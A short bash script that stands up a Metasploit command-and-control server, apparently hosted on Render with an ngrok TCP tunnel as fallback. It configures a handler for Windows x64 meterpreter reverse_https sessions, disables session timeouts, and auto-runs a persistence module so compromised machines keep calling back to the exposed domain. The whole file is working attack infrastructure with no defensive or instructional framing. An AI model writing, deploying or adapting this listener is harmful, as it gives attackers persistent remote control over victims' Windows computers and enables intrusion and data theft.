#!/bin/bash
echo "Starting Metasploit C2 Server..."

# If Render provides domain, use it
if [ ! -z "$RENDER_EXTERNAL_HOSTNAME" ]; then
    DOMAIN="$RENDER_EXTERNAL_HOSTNAME"
else
    # Fallback to ngrok
    /usr/local/bin/ngrok authtoken $NGROK_AUTH_TOKEN &
    sleep 3
    /usr/local/bin/ngrok tcp 4444 > /tmp/ngrok.log &
    sleep 5
    DOMAIN=$(grep -o "tcp://[^ ]*" /tmp/ngrok.log | head -1 | sed 's/tcp:\/\///')
fi

# Create Metasploit resource file
cat > /msf.rc << EOF
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 0.0.0.0
set LPORT 443
set ExitOnSession false
set SessionCommunicationTimeout 0
set SessionExpirationTimeout 999999
set AutoRunScript persistence -X -i 60 -p 8443 -r $DOMAIN
exploit -j
EOF

# Start Metasploit
msfconsole -r /msf.rc
